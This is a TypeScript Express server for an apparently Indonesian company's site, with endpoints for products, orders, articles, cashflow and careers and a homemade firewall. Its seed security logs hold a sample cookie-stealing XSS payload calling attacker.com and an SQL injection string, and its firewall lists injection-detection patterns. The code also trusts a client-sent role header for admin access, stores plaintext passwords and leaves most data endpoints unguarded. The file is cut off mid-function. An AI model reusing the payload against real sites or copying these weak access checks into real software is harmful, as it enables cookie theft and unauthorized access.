import express from "express";
import path from "path";
import { createServer as createViteServer } from "vite";
import { db, Order } from "./server/db";

const app = express();
const PORT = 3000;

// Enable JSON body parser
app.use(express.json());

// ==========================================
// PT Fas Technology Solutions CYBERSECURITY DEFENSE SYSTEMS
// ==========================================

// In-memory security logs
let securityLogs: Array<{
  id: string;
  timestamp: string;
  type: string;
  ip: string;
  endpoint: string;
  payload: string;
  severity: "low" | "medium" | "high" | "critical";
  status: "Blocked" | "Logged" | "Patched";
}> = [
  {
    id: "sec-1",
    timestamp: new Date(Date.now() - 3600000 * 4).toISOString(),
    type: "SQLi Attempt",
    ip: "198.51.100.42",
    endpoint: "/api/products",
    payload: "SELECT * FROM products WHERE status = 'active' OR '1'='1'",
    severity: "high",
    status: "Blocked"
  },
  {
    id: "sec-2",
    timestamp: new Date(Date.now() - 3600000 * 2).toISOString(),
    type: "XSS Attempt",
    ip: "203.0.113.88",
    endpoint: "/api/articles/art-1/comments",
    payload: "<script>fetch('http://attacker.com/steal?cookie=' + document.cookie)</script>",
    severity: "critical",
    status: "Blocked"
  },
  {
    id: "sec-3",
    timestamp: new Date(Date.now() - 1800000).toISOString(),
    type: "Unauthorized Admin Access",
    ip: "192.0.2.105",
    endpoint: "PUT /api/settings",
    payload: "Blocked configuration change by Customer account Budi",
    severity: "medium",
    status: "Blocked"
  }
];

// In-memory rate limiting map
const ipRequestCounts = new Map<string, { count: number, resetAt: number }>();

// Security configurations
let securityConfig = {
  wafEnabled: true,
  rateLimitEnabled: true,
  ipBlocklist: ["198.51.100.42", "203.0.113.88"],
  customCsp: "default-src 'self' 'unsafe-inline' 'unsafe-eval' https:; img-src 'self' data: https:;"
};

// Main Security Firewall Middleware
app.use((req, res, next) => {
  const clientIp = req.headers["x-forwarded-for"] || req.socket.remoteAddress || "127.0.0.1";
  const ipStr = Array.isArray(clientIp) ? clientIp[0] : String(clientIp).replace("::ffff:", "");

  // 1. Check if IP is explicitly blocklisted
  if (securityConfig.ipBlocklist.includes(ipStr)) {
    return res.status(403).json({
      success: false,
      message: `IP Anda (${ipStr}) diblokir oleh Firewall PT Fas Technology Solutions karena aktivitas mencurigakan. / Your IP is blocklisted.`
    });
  }

  // 2. Inject Enterprise-Grade Security Response Headers (Anti-Clickjacking, Anti-XSS, CSP, etc.)
  res.setHeader("X-Frame-Options", "DENY");
  res.setHeader("X-Content-Type-Options", "nosniff");
  res.setHeader("X-XSS-Protection", "1; mode=block");
  res.setHeader("Referrer-Policy", "strict-origin-when-cross-origin");
  res.setHeader("Content-Security-Policy", securityConfig.customCsp);

  // 3. Simple IP Rate Limiting
  if (securityConfig.rateLimitEnabled) {
    const now = Date.now();
    const limitWindow = 60 * 1000; // 1 minute
    const maxRequests = 100; // 100 requests per minute
    
    let rateData = ipRequestCounts.get(ipStr);
    if (!rateData || now > rateData.resetAt) {
      rateData = { count: 1, resetAt: now + limitWindow };
      ipRequestCounts.set(ipStr, rateData);
    } else {
      rateData.count++;
      if (rateData.count > maxRequests) {
        // Log to security audit trail
        const isAlreadyLogged = securityLogs.some(l => l.type === "Rate Limit Block" && l.ip === ipStr && (now - new Date(l.timestamp).getTime() < 30000));
        if (!isAlreadyLogged) {
          securityLogs.unshift({
            id: `sec-${Date.now()}`,
            timestamp: new Date().toISOString(),
            type: "Rate Limit Block",
            ip: ipStr,
            endpoint: req.originalUrl || req.url,
            payload: `Exceeded request threshold (${rateData.count}/${maxRequests} req/min)`,
            severity: "medium",
            status: "Blocked"
          });
        }
        return res.status(429).json({
          success: false,
          message: "Terlalu banyak permintaan (DDoS / Flood Protection). Silakan coba lagi nanti. / Too many requests."
        });
      }
    }
  }

  // 4. Web Application Firewall (WAF) Input Inspection (XSS & SQLi Injections)
  if (securityConfig.wafEnabled && req.path.startsWith("/api") && req.path !== "/api/security/simulate-attack") {
    const suspiciousPatterns = [
      { regex: /<script\b[^<]*(?:(?!<\/script>)<[^<]*)*<\/script>/gi, type: "XSS Attempt", severity: "critical" as const },
      { regex: /javascript:/gi, type: "XSS Attempt", severity: "high" as const },
      { regex: /onerror\s*=/gi, type: "XSS Attempt", severity: "high" as const },
      { regex: /onload\s*=/gi, type: "XSS Attempt", severity: "high" as const },
      { regex: /UNION\s+SELECT/gi, type: "SQLi Attempt", severity: "high" as const },
      { regex: /SELECT\s+.*\s+FROM/gi, type: "SQLi Attempt", severity: "high" as const },
      { regex: /OR\s+['"]?\d+['"]?\s*=\s*['"]?\d+/gi, type: "SQLi Attempt", severity: "high" as const },
      { regex: /DROP\s+TABLE/gi, type: "SQLi Attempt", severity: "critical" as const }
    ];

    const checkString = (str: string, location: string): boolean => {
      for (const pattern of suspiciousPatterns) {
        if (pattern.regex.test(str)) {
          // Log malicious attempt
          securityLogs.unshift({
            id: `sec-${Date.now()}`,
            timestamp: new Date().toISOString(),
            type: pattern.type,
            ip: ipStr,
            endpoint: req.originalUrl || req.url,
            payload: `[Location: ${location}] String match: "${str.slice(0, 100)}"`,
            severity: pattern.severity,
            status: "Blocked"
          });
          return true;
        }
      }
      return false;
    };

    const inspectObject = (obj: any, path: string): boolean => {
      if (!obj) return false;
      if (typeof obj === "string") {
        return checkString(obj, path);
      }
      if (typeof obj === "object") {
        for (const key in obj) {
          if (Object.prototype.hasOwnProperty.call(obj, key)) {
            if (inspectObject(obj[key], `${path}.${key}`)) {
              return true;
            }
          }
        }
      }
      return false;
    };

    if (inspectObject(req.body, "body") || inspectObject(req.query, "query") || inspectObject(req.params, "params")) {
      return res.status(400).json({
        success: false,
        message: "Aktivitas berbahaya terdeteksi oleh Web Application Firewall (WAF) PT Fas Technology Solutions! Permintaan diblokir demi keamanan sistem. / Request blocked by WAF."
      });
    }
  }

  // 5. Simulated Endpoint Authorization Guard
  const adminEndpoints = [
    { path: "/api/settings", methods: ["PUT"] },
    { path: "/api/products", methods: ["POST", "PUT", "DELETE"] },
    { path: "/api/articles", methods: ["POST", "PUT", "DELETE"] },
    { path: "/api/cashflow", methods: ["POST", "PUT", "DELETE"] },
    { path: "/api/faqs", methods: ["POST", "PUT", "DELETE"] }
  ];

  const matchedGuard = adminEndpoints.find(e => 
    req.path.startsWith(e.path) && e.methods.includes(req.method)
  );

  if (matchedGuard) {
    const clientRole = req.headers["x-user-role"];
    if (clientRole === "Customer") {
      securityLogs.unshift({
        id: `sec-${Date.now()}`,
        timestamp: new Date().toISOString(),
        type: "Unauthorized Admin Access",
        ip: ipStr,
        endpoint: `${req.method} ${req.originalUrl || req.path}`,
        payload: "Direct admin API manipulation blocked for Role: Customer",
        severity: "high",
        status: "Blocked"
      });
      return res.status(403).json({
        success: false,
        message: "Akses ditolak! Anda tidak memiliki izin untuk melakukan tindakan administratif ini. / Access denied."
      });
    }
  }

  next();
});

// Log API actions
app.use((req, res, next) => {
  if (req.path.startsWith("/api")) {
    console.log(`[API ${new Date().toISOString()}] ${req.method} ${req.path}`);
  }
  next();
});

// Helper functions for sensitive action Activity Logs
const getUserFromHeaders = (req: any) => {
  const user_email = (req.headers["x-user-email"] as string) || "system@fas.com";
  const user_name = (req.headers["x-user-name"] as string) || "System Engine";
  const user_role = (req.headers["x-user-role"] as string) || "System";
  return { user_email, user_name, user_role };
};

const addActivityLog = (
  req: any, 
  action: string, 
  details: string, 
  severity: "info" | "warning" | "danger" | "success" = "info"
) => {
  const store = db.get();
  if (!store.activityLogs) {
    store.activityLogs = [];
  }
  const { user_email, user_name, user_role } = getUserFromHeaders(req);
  const log = {
    id: `act-${Date.now()}-${Math.floor(1000 + Math.random() * 9000)}`,
    timestamp: new Date().toISOString(),
    user_email,
    user_name,
    user_role,
    action,
    details,
    severity
  };
  store.activityLogs.unshift(log);
  db.save();
};

// Activity Logs API endpoints
app.get("/api/activity-logs", (req, res) => {
  const store = db.get();
  if (!store.activityLogs) {
    store.activityLogs = [];
  }
  res.json(store.activityLogs);
});

app.post("/api/activity-logs/clear", (req, res) => {
  const store = db.get();
  store.activityLogs = [];
  db.save();
  addActivityLog(req, "Hapus Log Aktivitas", "Seluruh log audit riwayat aktivitas admin berhasil dibersihkan.", "danger");
  res.json({ success: true, message: "Logs cleared" });
});

// Authentication Routes
app.post("/api/auth/login", (req, res) => {
  const { email, password } = req.body;
  const store = db.get();
  const user = store.users.find(u => u.email === email && u.password === password);
  if (user) {
    res.json({
      success: true,
      user: {
        email: user.email,
        name: user.name,
        role: user.role,
        avatar: user.avatar
      }
    });
  } else {
    res.status(401).json({ success: false, message: "Email atau password salah / Invalid credentials" });
  }
});

app.post("/api/auth/register", (req, res) => {
  const { email, name, password } = req.body;
  const store = db.get();
  if (store.users.some(u => u.email === email)) {
    return res.status(400).json({ success: false, message: "Email sudah terdaftar / Email already registered" });
  }

  const newUser = {
    email,
    name,
    role: "Customer",
    password,
    avatar: "https://images.unsplash.com/photo-1535713875002-d1d0cf377fde?auto=format&fit=crop&q=80&w=150"
  };

  store.users.push(newUser);
  db.save();

  res.json({
    success: true,
    user: {
      email: newUser.email,
      name: newUser.name,
      role: newUser.role,
      avatar: newUser.avatar
    }
  });
});

// Settings Endpoints
app.get("/api/settings", (req, res) => {
  res.json(db.get().settings);
});

app.put("/api/settings", (req, res) => {
  const store = db.get();
  store.settings = { ...store.settings, ...req.body };
  db.save();
  addActivityLog(req, "Pembaruan Pengaturan", "Memperbarui konfigurasi parameter sistem dan payment gateway.", "info");
  res.json({ success: true, settings: store.settings });
});

// WhatsApp Gateway web-whatsapp.js Simulation Endpoints
app.post("/api/whatsapp/simulate-connect", (req, res) => {
  const store = db.get();
  store.settings.whatsapp_status = "connecting";
  db.save();
  
  addActivityLog(req, "Koneksi WhatsApp", "Memulai inisialisasi koneksi server ke WhatsApp Gateway.", "info");

  // Simulate progress to qr_ready in 2 seconds
  setTimeout(() => {
    const s = db.get();
    if (s.settings.whatsapp_status === "connecting") {
      s.settings.whatsapp_status = "qr_ready";
      // Generate a stable QR code image via qrserver
      s.settings.whatsapp_qr = "https://api.qrserver.com/v1/create-qr-code/?size=250x250&data=pt_fas_whatsapp_web_js_simulation_" + Date.now();
      db.save();
    }
  }, 2000);

  res.json({ success: true, status: "connecting" });
});

app.post("/api/whatsapp/simulate-scan", (req, res) => {
  const store = db.get();
  store.settings.whatsapp_status = "authenticated";
  store.settings.whatsapp_qr = "";
  db.save();
  
  addActivityLog(req, "Otentikasi WhatsApp", "Ponsel admin berhasil ditautkan via pemindaian simulasi QR Code.", "success");
  res.json({ success: true, status: "authenticated" });
});

app.post("/api/whatsapp/simulate-disconnect", (req, res) => {
  const store = db.get();
  store.settings.whatsapp_status = "disconnected";
  store.settings.whatsapp_qr = "";
  db.save();
  
  addActivityLog(req, "Disintegrasi WhatsApp", "Memutuskan koneksi WhatsApp Gateway aktif.", "warning");
  res.json({ success: true, status: "disconnected" });
});

// Financial Cashflow Endpoints
app.get("/api/cashflow", (req, res) => {
  const store = db.get();
  
  // Dynamic merger of Completed/Paid orders as cashflow income
  const orderIncomes = (store.orders || [])
    .filter(o => o.status === "Paid" || o.status === "Completed")
    .map(o => ({
      id: o.id,
      date: o.created_at ? o.created_at.split("T")[0] : new Date().toISOString().split("T")[0],
      type: "income" as const,
      category: "Product Sale",
      description: `E-Commerce Order: ${o.order_number} (${o.customer_name} via ${o.payment_method || "Online Gate"})`,
      amount: o.total,
      created_at: o.created_at || new Date().toISOString()
    }));

  const manualCashflow = store.cashflow || [];
  const mergedCashflow = [...orderIncomes, ...manualCashflow].sort((a, b) => b.date.localeCompare(a.date));

  res.json(mergedCashflow);
});

app.post("/api/cashflow", (req, res) => {
  const store = db.get();
  if (!store.cashflow) {
    store.cashflow = [];
  }
  
  const { date, type, category, description, amount } = req.body;
  
  if (!date || !type || !category || !description || amount === undefined) {
    return res.status(400).json({ error: "Missing required fields" });
  }

  const newTx = {
    id: "cf-" + Date.now(),
    date,
    type: type as "income" | "expense",
    category,
    description,
    amount: Number(amount),
    created_at: new Date().toISOString()
  };

  store.cashflow.push(newTx);
  db.save();
  
  addActivityLog(
    req, 
    "Tambah Transaksi Keuangan", 
    `Menambahkan transaksi ${type === "income" ? "pemasukan" : "pengeluaran"} sebesar Rp ${Number(amount).toLocaleString("id-ID")} (${category} - ${description})`, 
    "success"
  );
  
  res.json({ success: true, transaction: newTx });
});

app.put("/api/cashflow/:id", (req, res) => {
  const store = db.get();
  const { id } = req.params;
  const { date, type, category, description, amount } = req.body;

  if (!store.cashflow) {
    store.cashflow = [];
  }

  const idx = store.cashflow.findIndex(t => t.id === id);
  if (idx === -1) {
    return res.status(404).json({ error: "Transaction not found" });
  }

  const oldTx = store.cashflow[idx];
  store.cashflow[idx] = {
    ...store.cashflow[idx],
    date: date || store.cashflow[idx].date,
    type: (type || store.cashflow[idx].type) as "income" | "expense",
    category: category || store.cashflow[idx].category,
    description: description || store.cashflow[idx].description,
    amount: amount !== undefined ? Number(amount) : store.cashflow[idx].amount
  };

  db.save();
  
  addActivityLog(
    req, 
    "Ubah Transaksi Keuangan", 
    `Mengubah transaksi [ID: ${id}] dari Rp ${oldTx.amount.toLocaleString("id-ID")} menjadi Rp ${store.cashflow[idx].amount.toLocaleString("id-ID")}`, 
    "info"
  );
  
  res.json({ success: true, transaction: store.cashflow[idx] });
});

app.delete("/api/cashflow/:id", (req, res) => {
  const store = db.get();
  const { id } = req.params;

  if (!store.cashflow) {
    store.cashflow = [];
  }

  const tx = store.cashflow.find(t => t.id === id);
  const initialLen = store.cashflow.length;
  store.cashflow = store.cashflow.filter(t => t.id !== id);

  if (store.cashflow.length === initialLen) {
    return res.status(404).json({ error: "Transaction not found" });
  }

  db.save();
  
  if (tx) {
    addActivityLog(
      req, 
      "Hapus Transaksi Keuangan", 
      `Menghapus transaksi keuangan [ID: ${id}] (${tx.type === "income" ? "Pemasukan" : "Pengeluaran"}: ${tx.description} senilai Rp ${tx.amount.toLocaleString("id-ID")})`, 
      "danger"
    );
  }
  
  res.json({ success: true });
});

// Articles/Blog Endpoints
app.get("/api/articles", (req, res) => {
  const { category, tag, search, include_drafts } = req.query;
  let articles = db.get().articles;

  if (include_drafts !== "true") {
    articles = articles.filter(a => a.status === "published");
  }

  if (category) {
    articles = articles.filter(a => a.category_id === category);
  }

  if (tag) {
    articles = articles.filter(a => a.tags.includes(tag as string));
  }

  if (search) {
    const s = (search as string).toLowerCase();
    articles = articles.filter(a => 
      a.title.id.toLowerCase().includes(s) || 
      a.title.en.toLowerCase().includes(s) || 
      a.excerpt.id.toLowerCase().includes(s) || 
      a.excerpt.en.toLowerCase().includes(s) || 
      a.content.id.toLowerCase().includes(s) || 
      a.content.en.toLowerCase().includes(s)
    );
  }

  res.json(articles);
});

app.get("/api/articles/:slug", (req, res) => {
  const store = db.get();
  const article = store.articles.find(a => a.slug === req.params.slug);
  if (article) {
    article.views += 1;
    db.save();
    res.json(article);
  } else {
    res.status(404).json({ message: "Artikel tidak ditemukan / Article not found" });
  }
});

app.post("/api/articles", (req, res) => {
  const store = db.get();
  const newArticle = {
    id: `art-${Date.now()}`,
    views: 0,
    comments: [],
    created_at: new Date().toISOString(),
    ...req.body
  };
  
  // Auto-generate slug
  if (!newArticle.slug) {
    newArticle.slug = newArticle.title.id.toLowerCase()
      .replace(/[^a-z0-9]+/g, "-")
      .replace(/(^-|-$)+/g, "");
  }

  store.articles.unshift(newArticle);
  db.save();
  res.json({ success: true, article: newArticle });
});

app.put("/api/articles/:id", (req, res) => {
  const store = db.get();
  const idx = store.articles.findIndex(a => a.id === req.params.id);
  if (idx !== -1) {
    store.articles[idx] = { ...store.articles[idx], ...req.body };
    db.save();
    res.json({ success: true, article: store.articles[idx] });
  } else {
    res.status(404).json({ message: "Artikel tidak ditemukan / Article not found" });
  }
});

app.delete("/api/articles/:id", (req, res) => {
  const store = db.get();
  const index = store.articles.findIndex(a => a.id === req.params.id);
  if (index !== -1) {
    store.articles.splice(index, 1);
    db.save();
    res.json({ success: true });
  } else {
    res.status(404).json({ message: "Artikel tidak ditemukan / Article not found" });
  }
});

app.post("/api/articles/:id/comments", (req, res) => {
  const store = db.get();
  const article = store.articles.find(a => a.id === req.params.id);
  if (article) {
    const newComment = {
      id: `c-${Date.now()}`,
      name: req.body.name,
      email: req.body.email,
      text: req.body.text,
      created_at: new Date().toISOString()
    };
    article.comments.push(newComment);
    db.save();
    res.json({ success: true, comment: newComment });
  } else {
    res.status(404).json({ message: "Artikel tidak ditemukan / Article not found" });
  }
});

// Categories
app.get("/api/categories", (req, res) => {
  res.json(db.get().categories);
});

// Products Endpoints
app.get("/api/products", (req, res) => {
  const { include_inactive } = req.query;
  let products = db.get().products;
  if (include_inactive !== "true") {
    products = products.filter(p => p.status === "active");
  }
  res.json(products);
});

app.post("/api/products", (req, res) => {
  const store = db.get();
  const newProduct = {
    id: `prod-${Date.now()}`,
    status: "active",
    created_at: new Date().toISOString(),
    ...req.body
  };

  if (!newProduct.slug) {
    newProduct.slug = newProduct.name.id.toLowerCase()
      .replace(/[^a-z0-9]+/g, "-")
      .replace(/(^-|-$)+/g, "");
  }

  store.products.unshift(newProduct);
  db.save();
  
  addActivityLog(
    req, 
    "Tambah Produk Baru", 
    `Membuat produk baru '${newProduct.name.id}' dengan harga Rp ${newProduct.price.toLocaleString("id-ID")} (Tipe: ${newProduct.type === "software" ? "Software/Lisensi" : "Jasa Jaringan"})`, 
    "success"
  );
  
  res.json({ success: true, product: newProduct });
});

app.put("/api/products/:id", (req, res) => {
  const store = db.get();
  const idx = store.products.findIndex(p => p.id === req.params.id);
  if (idx !== -1) {
    const oldProduct = store.products[idx];
    store.products[idx] = { ...store.products[idx], ...req.body };
    db.save();
    
    addActivityLog(
      req, 
      "Ubah Rincian Produk", 
      `Memperbarui produk '${store.products[idx].name.id}' [ID: ${req.params.id}] (Harga lama: Rp ${oldProduct.price.toLocaleString("id-ID")} -> Harga baru: Rp ${store.products[idx].price.toLocaleString("id-ID")}, Stok: ${store.products[idx].stock})`, 
      "info"
    );
    
    res.json({ success: true, product: store.products[idx] });
  } else {
    res.status(404).json({ message: "Produk tidak ditemukan / Product not found" });
  }
});

app.delete("/api/products/:id", (req, res) => {
  const store = db.get();
  const index = store.products.findIndex(p => p.id === req.params.id);
  if (index !== -1) {
    const p = store.products[index];
    store.products.splice(index, 1);
    db.save();
    
    addActivityLog(
      req, 
      "Hapus Produk", 
      `Menghapus produk '${p.name.id}' [ID: ${req.params.id}] dari katalog.`, 
      "danger"
    );
    
    res.json({ success: true });
  } else {
    res.status(404).json({ message: "Produk tidak ditemukan / Product not found" });
  }
});

// Orders Endpoints
app.get("/api/orders", (req, res) => {
  const { email } = req.query;
  let orders = db.get().orders;
  if (email) {
    orders = orders.filter(o => o.user_email === email);
  }
  res.json(orders);
});

app.post("/api/orders", (req, res) => {
  const store = db.get();
  const { user_email, customer_name, payment_method, items } = req.body;

  // Validate and subtract stocks
  const orderItems = [];
  let total = 0;
  const licenses: string[] = [];

  for (const item of items) {
    const p = store.products.find(prod => prod.id === item.product_id);
    if (!p) return res.status(404).json({ message: `Produk ${item.product_id} tidak ditemukan` });
    
    if (p.type === "software" && p.stock < item.quantity) {
      return res.status(400).json({ message: `Stok untuk ${p.name.id} tidak mencukupi / Insufficient stock` });
    }

    if (p.type === "software") {
      p.stock -= item.quantity;
      // Generate License Keys (e.g. FASG-XXXX-XXXX-XXXX)
      for (let i = 0; i < item.quantity; i++) {
        const randPart1 = Math.floor(1000 + Math.random() * 9000);
        const randPart2 = Math.floor(1000 + Math.random() * 9000);
        const randPart3 = Math.floor(1000 + Math.random() * 9000);
        licenses.push(`FASG-${randPart1}-${randPart2}-KEY-${p.id.slice(-4).toUpperCase()}`);
      }
    }

    total += p.price * item.quantity;
    orderItems.push({
      product_id: p.id,
      product_name: p.name.id,
      quantity: item.quantity,
      price: p.price
    });
  }

  const orderNum = `ORD-${new Date().toISOString().slice(0, 10).replace(/-/g, "")}-${Math.floor(100 + Math.random() * 900)}`;

  const newOrder: Order = {
    id: `ord-${Date.now()}`,
    user_email,
    customer_name,
    order_number: orderNum,
    total,
    status: "Pending",
    payment_method,
    items: orderItems,
    licenses,
    created_at: new Date().toISOString()
  };

  store.orders.unshift(newOrder);
  db.save();
  res.json({ success: true, order: newOrder });
});

app.post("/api/orders/:id/pay", (req, res) => {
  const store = db.get();
  const order = store.orders.find(o => o.id === req.params.id);
  if (order) {
    order.status = "Paid";
    // If completed simulation instantly
    setTimeout(() => {
      order.status = "Completed";
      db.save();
    }, 1500);

    db.save();
    res.json({ success: true, order });
  } else {
    res.status(404).json({ message: "Order tidak ditemukan / Order not found" });
  }
});

app.put("/api/orders/:id/status", (req, res) => {
  const store = db.get();
  const order = store.orders.find(o => o.id === req.params.id);
  if (order) {
    order.status = req.body.status;
    db.save();
    res.json({ success: true, order });
  } else {
    res.status(404).json({ message: "Order tidak ditemukan / Order not found" });
  }
});

app.delete("/api/orders/:id", (req, res) => {
  const store = db.get();
  const index = store.orders.findIndex(o => o.id === req.params.id);
  if (index !== -1) {
    store.orders.splice(index, 1);
    db.save();
    res.json({ success: true });
  } else {
    res.status(404).json({ message: "Order tidak ditemukan / Order not found" });
  }
});

// Testimonials
app.get("/api/testimonials", (req, res) => {
  const { include_hidden } = req.query;
  let items = db.get().testimonials;
  if (include_hidden !== "true") {
    items = items.filter(t => t.status === "visible");
  }
  res.json(items);
});

app.post("/api/testimonials", (req, res) => {
  const store = db.get();
  const newT = {
    id: `t-${Date.now()}`,
    status: "visible",
    rating: 5,
    ...req.body
  };
  store.testimonials.push(newT);
  db.save();
  res.json({ success: true, testimonial: newT });
});

app.put("/api/testimonials/:id", (req, res) => {
  const store = db.get();
  const idx = store.testimonials.findIndex(t => t.id === req.params.id);
  if (idx !== -1) {
    store.testimonials[idx] = { ...store.testimonials[idx], ...req.body };
    db.save();
    res.json({ success: true, testimonial: store.testimonials[idx] });
  } else {
    res.status(404).json({ message: "Testimoni tidak ditemukan" });
  }
});

app.delete("/api/testimonials/:id", (req, res) => {
  const store = db.get();
  const idx = store.testimonials.findIndex(t => t.id === req.params.id);
  if (idx !== -1) {
    store.testimonials.splice(idx, 1);
    db.save();
    res.json({ success: true });
  } else {
    res.status(404).json({ message: "Testimoni tidak ditemukan" });
  }
});

// FAQs
app.get("/api/faqs", (req, res) => {
  const faqs = [...db.get().faqs].sort((a, b) => a.order - b.order);
  res.json(faqs);
});

app.post("/api/faqs", (req, res) => {
  const store = db.get();
  const newF = {
    id: `faq-${Date.now()}`,
    order: store.faqs.length + 1,
    ...req.body
  };
  store.faqs.push(newF);
  db.save();
  
  addActivityLog(
    req, 
    "Tambah FAQ Baru", 
    `Membuat FAQ baru: '${newF.question.id}'`, 
    "success"
  );
  
  res.json({ success: true, faq: newF });
});

app.put("/api/faqs/:id", (req, res) => {
  const store = db.get();
  const idx = store.faqs.findIndex(f => f.id === req.params.id);
  if (idx !== -1) {
    store.faqs[idx] = { ...store.faqs[idx], ...req.body };
    db.save();
    
    addActivityLog(
      req, 
      "Ubah FAQ", 
      `Mengubah isi FAQ '${store.faqs[idx].question.id}' [ID: ${req.params.id}]`, 
      "info"
    );
    
    res.json({ success: true, faq: store.faqs[idx] });
  } else {
    res.status(404).json({ message: "FAQ tidak ditemukan" });
  }
});

app.delete("/api/faqs/:id", (req, res) => {
  const store = db.get();
  const idx = store.faqs.findIndex(f => f.id === req.params.id);
  if (idx !== -1) {
    const faq = store.faqs[idx];
    store.faqs.splice(idx, 1);
    db.save();
    
    addActivityLog(
      req, 
      "Hapus FAQ", 
      `Menghapus FAQ: '${faq.question.id}' [ID: ${req.params.id}]`, 
      "danger"
    );
    
    res.json({ success: true });
  } else {
    res.status(404).json({ message: "FAQ tidak ditemukan" });
  }
});

// Hero Slides
app.get("/api/hero-slides", (req, res) => {
  const slides = [...db.get().heroSlides].sort((a, b) => a.order - b.order);
  res.json(slides);
});

app.post("/api/hero-slides", (req, res) => {
  const store = db.get();
  const newS = {
    id: `slide-${Date.now()}`,
    order: store.heroSlides.length + 1,
    status: "active",
    ...req.body
  };
  store.heroSlides.push(newS);
  db.save();
  res.json({ success: true, slide: newS });
});

app.put("/api/hero-slides/:id", (req, res) => {
  const store = db.get();
  const idx = store.heroSlides.findIndex(s => s.id === req.params.id);
  if (idx !== -1) {
    store.heroSlides[idx] = { ...store.heroSlides[idx], ...req.body };
    db.save();
    res.json({ success: true, slide: store.heroSlides[idx] });
  } else {
    res.status(404).json({ message: "Hero slide tidak ditemukan" });
  }
});

app.delete("/api/hero-slides/:id", (req, res) => {
  const store = db.get();
  const idx = store.heroSlides.findIndex(s => s.id === req.params.id);
  if (idx !== -1) {
    store.heroSlides.splice(idx, 1);
    db.save();
    res.json({ success: true });
  } else {
    res.status(404).json({ message: "Hero slide tidak ditemukan" });
  }
});

// Careers & Applications Endpoints
app.get("/api/jobs", (req, res) => {
  const store = db.get();
  if (!store.jobs) {
    store.jobs = [];
  }
  const clientRole = req.headers["x-user-role"];
  if (clientRole && clientRole !== "Customer") {
    return res.json(store.jobs);
  } else {
    return res.json(store.jobs.filter(j => j.active));
  }
});

app.post("/api/jobs", (req, res) => {
  const store = db.get();
  if (!store.jobs) store.jobs = [];
  
  const newJob = {
    id: `job-${Date.now()}`,
    title: req.body.title || { id: "Posisi Baru", en: "New Position" },
    department: req.body.department || { id: "Teknologi", en: "Technology" },
    division: req.body.division || "Core Engineering",
    location: req.body.location || { id: "Jakarta Selatan (Hybrid)", en: "South Jakarta (Hybrid)" },
    type: req.body.type || "Full-time",
    experience: req.body.experience || { id: "Minimal 2 Tahun", en: "Minimum 2 Years" },
    salary: req.body.salary || { id: "Kompetitif", en: "Competitive" },
    description: req.body.description || { id: "", en: "" },
    requirements: req.body.requirements || { id: [], en: [] },
    responsibilities: req.body.responsibilities || { id: [], en: [] },
    active: req.body.active !== undefined ? req.body.active : true,
    created_at: new Date().toISOString()
  };
  
  store.jobs.unshift(newJob);
  db.save();
  
  addActivityLog(
    req, 
    "Tambah Lowongan Karir", 
    `Membuka lowongan karir baru untuk posisi '${newJob.title.id}' di divisi ${newJob.division}.`, 
    "success"
  );
  
  res.json({ success: true, job: newJob });
});

app.put("/api/jobs/:id", (req, res) => {
  const store = db.get();
  if (!store.jobs) store.jobs = [];
  
  const idx = store.jobs.findIndex(j => j.id === req.params.id);
  if (idx !== -1) {
    store.jobs[idx] = { ...store.jobs[idx], ...req.body };
    db.save();
    
    addActivityLog(
      req, 
      "Ubah Lowongan Karir", 
      `Memperbarui rincian lowongan karir '${store.jobs[idx].title.id}' [ID: ${req.params.id}]`, 
      "info"
    );
    
    res.json({ success: true, job: store.jobs[idx] });
  } else {
    res.status(404).json({ message: "Lowongan tidak ditemukan" });
  }
});

app.delete("/api/jobs/:id", (req, res) => {
  const store = db.get();
  if (!store.jobs) store.jobs = [];
  
  const idx = store.jobs.findIndex(j => j.id === req.params.id);
  if (idx !== -1) {
    const job = store.jobs[idx];
    store.jobs.splice(idx, 1);
    db.save();
    
    addActivityLog(
      req, 
      "Hapus Lowongan Karir", 
      `Menghapus lowongan karir '${job.title.id}' [ID: ${req.params.id}]`, 
      "danger"
    );
    
    res.json({ success: true });
  } else {
    res.status(404).json({ message: "Lowongan tidak ditemukan" });
  }
});

app.get("/api/applications", (req, res) => {
  const store = db.get();
  if (!store.applications) {
    store.applications = [];
  }
  res.json(store.applications);
});

app.post("/api/applications", (req, res) => {
  const store = db.get();
  if (!store.applications) store.applications = [];
  
  const newApp = {
    id: `app-${Date.now()}-${Math.floor(1000 + Math.random() * 9000)}`,
    job_id: req.body.job_id,
    job_title: req.body.job_title,
    name: req.body.name,
    email: req.body.email,
    phone: req.body.phone,
    linkedin_url: req.body.linkedin_url || "",
    portfolio_url: req.body.portfolio_url || "",
    cover_letter: req.body.cover_letter,
    status: "pending" as any,
    created_at: new Date().toISOString()
  };
  
  store.applications.unshift(newApp);
  db.save();
  
  addActivityLog(
    req, 
    "Lamaran Karir Masuk", 
    `Pendaftaran pelamar baru '${newApp.name}' (${newApp.email}) untuk posisi '${newApp.job_title}'.`, 
    "success"
  );
  
  res.json({ success: true, application: newApp });
});

app.get("/api/applications/:id", (req, res) => {
  const store = db.get();
  if (!store.applications) store.applications = [];
  const app = store.applications.find(a => a.id === req.params.id);
  if (app) {
    res.json(app);
  } else {
    res.status(404).json({ message: "Application not found / Lamaran tidak ditemukan" });
  }
});

app.put("/api/applications/:id/status", (req, res) => {
  const store = db.get();
  if (!store.applications) store.applications = [];
  
  const idx = store.applications.findIndex(a => a.id === req.params.id);
  if (idx !== -1) {
    const oldStatus = store.applications[idx].status;
    store.applications[idx].status = req.body.status as any;
    db.save();
    
    addActivityLog(
      req, 
      "Update Status Pelamar", 
      `Mengubah status pelamar '${store.applications[idx].name}' (${store.applications[idx].job_title}) dari '${oldStatus}' menjadi '${req.body.status}'.`, 
      "info"
    );
    
    res.json({ success: true, application: store.applications[idx] });
  } else {
    res.status(404).json({ message: "Pelamar tidak ditemukan" });
  }
});

// Newsletter
app.get("/api/subscribers", (req, res) => {
  res.json(db.get().subscribers);
});

app.post("/api/subscribers", (req, res) => {
  const store = db.get();
  const { email } = req.body;
  if (!email) return res.status(400).json({ message: "Email required" });
  if (!store.subscribers.includes(email)) {
    store.subscribers.push(email);
    db.save();
  }
  res.json({ success: true });
});

// Stats
app.get("/api/stats", (req, res) => {
  const store = db.get();
  
  // Total Revenue
  const completedOrders = store.orders.filter(o => o.status === "Paid" || o.status === "Completed");
  const totalRevenue = completedOrders.reduce((sum, o) => sum + o.total, 0);

  // Current Month Revenue
  const currentMonthStr = new Date().toISOString().substring(0, 7);
  const currentMonthOrders = store.orders.filter(o => 
    (o.status === "Paid" || o.status === "Completed") && 
    o.created_at && o.created_at.startsWith(currentMonthStr)
  );
